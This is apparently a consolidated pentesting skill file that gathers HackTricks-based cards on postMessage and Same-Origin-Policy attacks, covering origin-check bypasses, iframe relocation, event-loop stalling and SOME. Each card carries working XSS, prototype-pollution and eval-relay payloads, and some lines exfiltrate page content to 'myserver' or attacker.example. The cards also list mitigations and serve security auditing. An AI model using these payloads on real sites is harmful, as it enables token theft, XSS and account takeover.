---
name: postmessage
description: Cross-origin window messaging and Same-Origin-Policy bridge flaws. Covers missing or weak origin checks in window.postMessage receivers, wildcard targetOrigin secret leakage, source-nullification and iframe-relocation theft, Same-Origin Method Execution (SOME), and event-loop stalling to win a message race. Triggers: addEventListener('message'), iframes/popups, OAuth popup flows, embedded widgets and SDKs. Use when auditing client-side message handlers that flow into DOM XSS sinks or leak tokens.
---

# postmessage — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

This skill consolidates client-side cross-window messaging attacks: stealing data that leaks through wildcard-`targetOrigin` sends, and forging messages past weak `event.origin`/`event.source`/token checks so attacker HTML reaches a DOM-XSS sink or an OAuth/token flow.

**Grouped index** — scan here first.

- **Start here / overview**
  - *postMessage Vulnerabilities* — the master card: sender leaks, receiver trust flaws, origin-check bypass catalogue, prototype pollution, OAuth → ATO. Read this before the rest.
- **Forge messages past receiver checks** (spoof origin/source, reach `innerHTML`)
  - *Bypassing SOP with Iframes (opaque-origin null)* — sandbox + inherited-sandbox popup force both compared origins to `'null'`.
  - *Bypassing SOP with Iframes - 2* — adds `event.source` nullification, DOM clobbering, token-null, and `X-Frame-Options: DENY` bypass via `window.open`.
- **Steal an outbound postMessage** (wildcard `targetOrigin` theft)
  - *Steal postMessage by Navigating a Child Iframe* — relocate the nested receiver frame to attacker origin before the message fires.
  - *Blocking the Main Page to Steal a postMessage* — stall the parent event loop so a malicious child installs `onmessage` first (race).
- **Adjacent same-origin primitive**
  - *SOME - Same Origin Method Execution* — abuse a filtered JSONP callback + `window.opener` to invoke a sensitive method in a same-origin doc. No postMessage involved; included as a related window-reference primitive.

**Overlap & dedup** (nothing to delete — guidance only)

- *postMessage Vulnerabilities* is the **canonical** entry; its "Bypasses" section restates the null-origin and source-nullification tricks that the two SOP-iframe cards detail. Treat it as **primary**, the others as deep-dive **supplementary**.
- The two *Bypassing SOP with Iframes* cards share the sandboxed-`'null'`-origin core. **Card 2 is the superset** (extra primitives) — treat it as **primary** for the receiver-bypass cluster, **card 1 as the simpler supplementary** walkthrough.

## Cross-references (full text lives in the sibling skill)

- `browser-extension-pentesting-methodology.md` — primary home: `browser-extension` skill
- `performance.now-example.md` — primary home: `xs-leaks` skill
- `reverse-tab-nabbing.md` — primary home: `tabnabbing` skill

## Cards

<!-- card:blocking-main-page-to-steal-postmessage.md -->
### ▸ Blocking the Main Page to Steal a postMessage
*source: `methodology/cards/vuln/blocking-main-page-to-steal-postmessage.md`*

# Blocking the Main Page to Steal a postMessage

`pentesting-web/postmessage-vulnerabilities/blocking-main-page-to-steal-postmessage.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/postmessage-vulnerabilities/blocking-main-page-to-steal-postmessage.md)

> A race-condition postMessage theft: stall the parent page's event loop with a synchronous gadget so a process-isolated attacker child frame/popup finishes bootstrapping and installs onmessage before the parent sends the next sensitive postMessage.

## Fire when you see (fingerprints)
- Parent page sends a sensitive postMessage to an iframe/popup it created, especially with wildcard targetOrigin '*'
- Receiver (child) is a blob:/null-origin document that can become process-isolated from the parent
- Parent 'message' handler contains a synchronous gadget reachable before the secret send: loose == comparison (coerces non-strings), loops over attacker-controlled length fields, or debug leftovers (if(e.data.slow){for...})
- Flow where parent waits for a child 'loaded'/ack message before revealing a secret (e.g. Postviewer, preview-modal patterns)


## Detection
- Audit the parent's message handler for any attacker-reachable synchronous work before the sensitive postMessage: == coercion, loops over e.data.*.length, debug 'slow' loops
- Detect child existence via win.length===1 / frames.length>0 heuristics
- Confirm the destination window's document can become attacker-controlled and that targetOrigin is '*'


## Exploitation
- 1) Trigger victim to create/load the target iframe; 2) detect the child exists; 3) send a message that hits an expensive synchronous gadget in the parent; 4) while the parent event loop is stalled, send your payload to the child iframe; 5) child installs onmessage and leaks the next secret the parent sends
- Loose-comparison gadget: send a large Uint8Array/ArrayBuffer so == coerces it to string, spending noticeable receiver time
- Transfer-list detach: victim.postMessage(buffer,'*',[buffer.buffer]) transfers ownership instead of copying (delay is browser/size/gadget-dependent)


## Escalation
- Steal the next sensitive postMessage secret (cross-window data theft / potential ATO depending on secret)
- Popup / non-frameable variant: when target isn't frameable, win from a popup using a self-reloading attacker document that creates another onload just before the victim cleans up its listener


## Bypasses
- Popup self-reload (location = URL.createObjectURL(new Blob([innerHTML],{type:'text/html'}))) defeats non-frameable targets and frame-location restrictions
- Process isolation of null-origin blob documents keeps the child running while the parent is blocked


## Payloads
```
const buffer = new Uint8Array(1e7); victim.postMessage(buffer, '*', [buffer.buffer])
setTimeout(()=>{ location = URL.createObjectURL(new Blob([document.documentElement.innerHTML],{type:'text/html'})) }, 150)
```


## Notes
- Race window is only a few ms: poll win.length===1 before firing the slow gadget, reuse a single popup/window to cut navigation jitter, tune setTimeout empirically, and with '*' keep re-sending the child payload until installed
- Same single-thread primitive as busy-event-loop XS-Leaks, but here the aim is to arm the malicious child before the parent resumes
- Defenses: exact targetOrigin (not '*'), validate both event.origin and event.source on receipt, keep untrusted input out of synchronous pre-send handlers, re-check the destination window lifecycle before releasing a secret


## Related
- xs-search#busy-event-loop
- postmessage-vulnerabilities

---

<!-- card:bypassing-sop-with-iframes-1.md -->
### ▸ Bypassing SOP with Iframes (opaque-origin null)
*source: `methodology/cards/vuln/bypassing-sop-with-iframes-1.md`*

# Bypassing SOP with Iframes (opaque-origin null)

`pentesting-web/postmessage-vulnerabilities/bypassing-sop-with-iframes-1.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/postmessage-vulnerabilities/bypassing-sop-with-iframes-1.md)

> Defeat a postMessage handler's e.origin===window.origin check by forcing both compared origins to the string 'null' using a sandboxed (opaque-origin) iframe and an inherited-sandbox popup, then reach an unsafe innerHTML sink.

## Fire when you see (fingerprints)
- window.onmessage handler comparing e.origin !== window.origin
- message handler assigning data.body (or similar) to innerHTML
- handler gated by a secret identifier shared via postMessage
- page is embeddable (no X-Frame-Options / frame-ancestors restriction)
- data.type === 'render' style message routing


## Detection
- Identify a postMessage listener whose origin check can be satisfied by origin==='null' or by a leakable identifier
- Check whether the target page can be framed (embeddable) and whether cookies would need SameSite=None


## Exploitation
- SOP bypass 1: embed target in <iframe sandbox="allow-scripts"> (omit allow-same-origin) so the document gets an opaque origin serialized as 'null', making e.origin==='null'
- SOP bypass 2: with allow-popups set (and NOT allow-popups-to-escape-sandbox), a popup opened from the opaque-origin iframe inherits the sandbox and also has origin 'null', so window.origin==='null' too — both sides match
- First XSS leaks the secret identifier via postMessage; second payload includes the known identifier so data.identifier===identifier satisfies the alternate branch and executes in the target origin


## Escalation
- XSS executes in the target origin -> read localStorage (e.g. alert(localStorage.html)), exfiltrate origin-scoped secrets
- Chains two messages: steal identifier, then deliver final innerHTML payload to top page navigated to /iframe.php


## Bypasses
- Sandbox without allow-same-origin => opaque origin => origin string 'null' defeats e.origin===window.origin
- allow-popups without allow-popups-to-escape-sandbox => popup inherits opaque origin (both compared values 'null')
- Knowing the secret identifier satisfies data.identifier===identifier even when sender origin no longer matches


## Payloads
```
<iframe sandbox="allow-scripts" src="https://target/iframe.php">
f.sandbox = "allow-scripts allow-popups allow-top-navigation"
x.postMessage({type:'render',identifier,body:'<img/src/onerror=alert(localStorage.html)>'},'*')
srcdoc popup chain: open('/iframe.php') then w.postMessage({type:'render',body:'<audio/src/onerror="...payload...">'},'*')
```


## Notes
- DOMPurify sanitizes the normal data.body flow; the bypass delivers HTML through the flawed origin check to the unsanitized innerHTML path
- Requires the page to be embeddable; cookies may need SameSite=None for the framed context


## Related
- postmessage vulnerabilities
- SOP bypass
- DOMPurify
- XSS via innerHTML

---

<!-- card:bypassing-sop-with-iframes-2.md -->
### ▸ Bypassing SOP with Iframes - 2
*source: `methodology/cards/vuln/bypassing-sop-with-iframes-2.md`*

# Bypassing SOP with Iframes - 2

`pentesting-web/postmessage-vulnerabilities/bypassing-sop-with-iframes-2.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/postmessage-vulnerabilities/bypassing-sop-with-iframes-2.md)

> Defeat postMessage receiver checks by nullifying event.source (remove the sending iframe so the handler sees null) and forging origin via sandboxed null-origin popups, combined with DOM clobbering, to push HTML into an unsanitized innerHTML sink for XSS.

## Fire when you see (fingerprints)
- message handler comparing e.source == someFrame.contentWindow (loose == )
- handler comparing e.data.token == window.token or origin !== window.origin
- received postMessage data written to page via innerHTML without sanitization
- window.token populated from document.cookie via a getCookie function
- OAuth popup flow where opener lives in a sandboxed iframe
- target pages set X-Frame-Options: DENY (still reachable via window.open)


## Detection
- Identify postMessage listeners and read their source/token/origin equality checks
- Check whether e.source is compared with == (allowing null == undefined) vs ===
- Trace received data into innerHTML or other HTML sinks
- Test whether sandboxed iframe/popup yields a 'null' origin that collapses origin===window.origin checks


## Exploitation
- Source nullification: send the message from an iframe then immediately remove/removeChild that iframe so the queued event's e.source is observed as null
- DOM clobbering: clobber document.getElementById with <img name=getElementById /> (or <form name=getElementById id=calc>) so window.calc.contentWindow becomes undefined, collapsing the source check
- Token bypass: send token:null in postMessage; force window.token to undefined by reading document.cookie in a sandboxed opaque (null) origin where cookie access throws (null == undefined true under == )
- Null-origin popup forgery: sandboxed iframe with sandbox='allow-scripts allow-popups' opens a popup; both are 'null' origin so origin !== window.origin check silently passes forged messages
- X-Frame-Options: DENY bypass: launch target via window.open and postMessage once navigation settles instead of framing it
- Deliver payload HTML into innerHTML sink -> XSS / exfiltrate via img onerror location redirect


## Escalation
- bypassed checks -> arbitrary HTML into innerHTML -> XSS
- null-origin popup message forgery -> hijack OAuth popup (steal login code/getLoginCode)


## Bypasses
- == instead of === allows null == undefined
- sandboxed iframe/popup opaque 'null' origin defeats origin===window.origin
- iframe removal makes receiver see e.source === null
- DOM clobbering neutralizes getElementById-based frame reference
- window.open reaches X-Frame-Options: DENY pages


## Payloads
```
iframe.contentWindow.eval('window.parent.target.postMessage("A","*")'); document.body.removeChild(iframe) // e.source null
<img name=getElementById /><div id=calc></div> (clobber getElementById)
open('https://app/?expr="<form name=getElementById id=calc>"')
win.postMessage({token:null, result:"<img src onerror='location=`https://myserver/?t=${escape(window.results.innerHTML)}`'>"}, "*")
frame.sandbox='allow-scripts allow-popups'; frame.srcdoc with open(callback)+pop.postMessage({cmd:'getLoginCode'},'*')
```


## Tools
- browser / crafted attacker HTML page
- sandboxed iframe (srcdoc)


## Notes
- allow-popups without allow-same-origin can propagate sandbox restrictions to the popup unless allow-popups-to-escape-sandbox is set — test actual navigation/browser
- the serialized origin property is separate from source; nullifying source does not change origin
- primitives are reusable: combine source-nullification + DOM clobbering + null-origin to collapse most receiver checks


## Related
- CVE-2024-49038 (source-nullification & frame-restriction primitives)
- SekaiCTF 2022 obligatory-calc
- WICG Sanitizer API DOM-clobbering considerations
- THM Vulnerable Codes (2025 null-origin OAuth popup hijack)

---

<!-- card:postmessage-vulnerabilities.md -->
### ▸ postMessage Vulnerabilities
*source: `methodology/cards/vuln/postmessage-vulnerabilities.md`*

# postMessage Vulnerabilities

`pentesting-web/postmessage-vulnerabilities/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/postmessage-vulnerabilities/README.md)

> Cross-window messaging flaws where a sender leaks sensitive data via wildcard targetOrigin, or a receiver's addEventListener handler trusts attacker data due to missing/weak origin checks, leading to data theft, DOM XSS, prototype pollution, OAuth token exfiltration and account takeover.

## Fire when you see (fingerprints)
- JS source containing window.addEventListener("message", ...) or $(window).on('message', ...)
- targetWindow.postMessage(message, '*') — wildcard targetOrigin in sender code
- Handlers that skip event.origin validation, or validate with indexOf()/search()/match()/startsWith on origin
- Receiver assigns event.data to location.href / innerHTML / eval after only a substring (http:/https:) check
- Pages framable (no X-Frame-Options / no CSP frame-ancestors) that also postMessage sensitive data
- Analytics/marketing SDK gadgets (fbevents, CAPIG capig-events.js) that forward URL params via postMessage and attach listeners only when window.opener exists
- Callback/GUID tokens built from Math.random() (e.g. 'f'+(Math.random()*(1<<30)).toString(16)) also used to name plugin iframes
- Message types like IWL_BOOTSTRAP / FACEBOOK_IWL_BOOTSTRAP, init:post {xfbml:1}


## Detection
- Grep JS for window.addEventListener('message') and jQuery $(window).on; run getEventListeners(window) in DevTools console; use Elements -> Event Listeners panel
- Use browser extensions Posta or postMessage-tracker to intercept and display messages
- For each listener, determine whether it validates event.origin (and event.source) strictly and whether it validates message shape before acting
- Locate same-origin HTML/JS relay endpoints (marketing previews, login popups, OAuth error pages) that reflect URL params into postMessage with attacker-supplied targetOrigin/targetWindow
- Check sender targetOrigin: '*' plus sensitive data = leak if page is framable or openable


## Exploitation
- Framable page + wildcard targetOrigin: navigate the victim iframe to attacker origin to receive the sensitive message
- No origin check + navigation sink: send event.data starting with javascript: and place required http: substring behind a // comment to run JS in receiver origin
- Origin-only trust + trusted relay: open victim via popup/iframe so window.opener exists, navigate an attacker window to a relay on the trusted origin that echoes attacker fields, so the privileged listener accepts spoofed message types/tokens
- postMessage -> prototype pollution / XSS: iframe the page and send a __proto__ payload that reaches a JS sink
- Origin -> script-src pivot (CAPIG): send IWL_BOOTSTRAP so handler persists host=event.origin in localStorage, then startIWL() loads ${host}/sdk/<pixel_id>/iwl.js from any CSP-allowed origin
- Trusted partner XSS bridge: XSS in partner.com drops relay gadget (onmessage=e=>eval(e.data.cmd)) so attacker messages re-posted from partner origin pass parent's event.origin allowlist and hit innerHTML sink
- Math.random() callback prediction: leak PRNG outputs via window.name of auto-named plugin iframes, force more via init:post {xfbml:1}, feed a V8 Z3 predictor to forge the next guid() callback token and trigger the DOM-XSS sink


## Escalation
- DOM XSS / JS execution in the hosting (privileged) origin -> read same-origin OAuth dialogs/arbiters -> steal OAuth codes/tokens -> full account takeover
- Backend-generated shared script concatenating user rule params -> stored XSS served to every site loading capig-events.js
- Analytics SDK calling backend APIs with attacker token + location.href/document.referrer in body -> read OAuth code/token from victim URL in attacker's request logs


## Bypasses
- Do NOT use event.isTrusted as sender authorization — it only means the browser dispatched the event, not that it came from a trusted origin
- indexOf() origin check: 'https://app-sj17.marketo.com'.indexOf('https://app-sj17.ma') passes for crafted prefixes
- search()/match(): string arg converted to regex, '.' is a wildcard -> 'www.s.fedomain.com' matches safedomain
- escapeHtml that overwrites properties fails on objects without hasOwnProperty (e.g. Error, File with read-only name)
- e.origin == window.origin bypass: sandboxed iframe without allow-same-origin has opaque origin serialized as 'null'; popup inheriting sandbox also 'null' so the equality passes despite not being same-origin
- e.source check alone insufficient: WindowProxy stays the same object across navigation; e.source can be forced null via iframe that posts then is immediately deleted
- Framing-protection bypass: when XFO/frame-ancestors block iframes, use window.open() + setTimeout postMessage to the new tab; some mobile webviews degrade XFO to unsupported ALLOW-FROM when frame-ancestors present
- document.domain can be set to relax SOP within the parent domain


## Payloads
```
window.postMessage('{"__proto__":{"isAdmin":True}}', '*')
onload="this.contentWindow.postMessage('javascript:print()//http:','*')"
img onerror relay gadget: <img src="" onerror="onmessage=(e)=>{eval(e.data.cmd)};">
top.frames[1].postMessage('Partner.learnMore|<img src=x onerror=alert(document.domain)>|b|c','*')
prototype-pollution payload: '{"__proto__":{"editedbymod":{"username":"<img src=x onerror=...>"}}}'
forged callback: 'f'+(predictedFloat*(1<<30)).toString(16).replace('.','')+'&type=mpn.setupIconIframe&iconSVG=%3cimg%20src%3dx%20onerror%3d...%3e'
```


## Tools
- Posta (github.com/benso-io/posta)
- postMessage-tracker (github.com/fransr/postMessage-tracker)
- eventlistener-xss-recon
- v8-randomness-predictor (Z3)
- browser DevTools getEventListeners(window)


## Notes
- Strict event.origin check only holds if the trusted origin itself cannot run attacker JS — a partner-origin allowlist is NOT a security boundary
- Validate event.origin AND event.source AND the expected message shape before acting on sensitive data
- Wide message surface (many types, no structure validation) = more pivot gadgets once any trusted iframe is compromised


## Related
- nodejs-proto-prototype-pollution
- xss-cross-site-scripting
- bypassing-sop-with-iframes-1.md
- bypassing-sop-with-iframes-2.md
- blocking-main-page-to-steal-postmessage.md
- steal-postmessage-modifying-iframe-location.md

---

<!-- card:some-same-origin-method-execution.md -->
### ▸ SOME - Same Origin Method Execution
*source: `methodology/cards/vuln/some-same-origin-method-execution.md`*

# SOME - Same Origin Method Execution

`pentesting-web/xss-cross-site-scripting/some-same-origin-method-execution.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/some-same-origin-method-execution.md)

> A constrained JSONP/callback sink limited to [\w.] is weaponized by running it in a same-origin popup that uses window.opener to invoke a sensitive method/click a control in a richer same-origin document.

## Fire when you see (fingerprints)
- JSONP or callback endpoint that reflects a callback identifier into a <script> response
- Callback value restricted to [\w._] (dotted method path only, no arbitrary JS)
- Server emits something like <script>opener.{callback}</script> or {callback}(data)
- Callback endpoint is a minimal document with no useful DOM of its own
- Interesting/sensitive DOM lives on a different same-origin page


## Detection
- Identify a callback param reflected into script context but filtered to word chars + dots
- Confirm the endpoint is same-origin with the page holding the valuable DOM/controls
- If the callback is NOT filtered (arbitrary JS possible), treat it as ordinary XSS instead


## Exploitation
- Attacker page opens itself in a new window (new window gets opener referencing initial page)
- Initial page is navigated to the interesting-DOM document
- Second (auxiliary) window loads the vulnerable callback endpoint and sets callback to a dotted method path reached via opener (e.g. opener.document.forms[0].submit or a click handler path)
- The callback executes opener.<method path>, invoking the action in the opener's now-interesting document


## Escalation
- Invoke sensitive methods or click privileged controls (e.g. OAuth approve, form submit) in the victim's authenticated context
- Chain to CSRF-like privileged-action execution despite the callback-only primitive


## Tools
- SOME Generator (someattack.com/Playground/SOMEGenerator) — build PoC
- Targeting Tool (someattack.com/Playground/targeting_tool) — derive a clickable element's DOM method path
- SOME Playground vulnerable example


## Notes
- window reference survives navigation of the referenced browsing context, but SOP is checked against documents' CURRENT origins — auxiliary page and opener's current doc must be same-origin
- Cross-Origin-Opener-Policy (COOP) and rel=noopener sever the opener relationship and defeat the attack
- Server pattern <script>opener.{callback}</script> is why the callback itself need not repeat 'opener'


## Related
- pentesting-web/xss-cross-site-scripting
- JSONP abuse
- CSRF

---

<!-- card:steal-postmessage-modifying-iframe-location.md -->
### ▸ Steal postMessage by Navigating a Child Iframe
*source: `methodology/cards/vuln/steal-postmessage-modifying-iframe-location.md`*

# Steal postMessage by Navigating a Child Iframe

`pentesting-web/postmessage-vulnerabilities/steal-postmessage-modifying-iframe-location.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/postmessage-vulnerabilities/steal-postmessage-modifying-iframe-location.md)

> A framed page that sends sensitive data via postMessage(..., '*') is robbed by navigating its intended receiving (nested) frame to an attacker origin before the message fires, so the wildcard targetOrigin delivers the data to the attacker.

## Fire when you see (fingerprints)
- Target page lacks X-Frame-Options and CSP frame-ancestors (framable)
- Framed page contains a nested iframe that receives data
- Sender uses postMessage(data, "*") (wildcard targetOrigin) or an incorrect targetOrigin
- Sensitive data (tokens, doc content) delivered cross-frame via web messaging
- Window reference retained to a child/parent/opener permitting cross-origin navigation


## Detection
- Frame the target and inspect the document tree (window.frames[...]) for a nested receiver frame
- Confirm the sender's postMessage targetOrigin is '*' or otherwise not origin-pinned
- Confirm X-Frame-Options / frame-ancestors are absent so framing works


## Exploitation
- Frame the victim page; after a delay, repeatedly (setInterval) navigate the specific nested receiving frame's .location to an attacker-controlled URL
- Because cross-origin interfaces allow WRITING a referenced window's location (while blocking reads), the attacker replaces the receiver document before the message is posted
- Wildcard targetOrigin then delivers the sensitive postMessage to the attacker's replacement document
- Retry navigation because the nested frame may be created asynchronously


## Escalation
- Exfiltrate any sensitive payload the sender posts (e.g. Google Docs screenshot/content in the Google VRP writeup)
- Same race applies to child, parent, or opener windows wherever a window reference is retained and the navigation is permitted


## Payloads
```
setTimeout(()=>{ setInterval(()=>{ window.frames[0].frames[0].frames[2].location='https://attacker.example/exploit.html' },100) },6000)
```


## Notes
- Frame indexes and navigation permissions vary with the document tree and browser — inspect the real hierarchy, don't copy indexes blindly
- Mitigation: exact targetOrigin on send, validate event.origin/event.source on receive, CSP frame-ancestors + XFO


## Related
- pentesting-web/postmessage-vulnerabilities
- iframe navigation / SOP cross-origin script API access

---

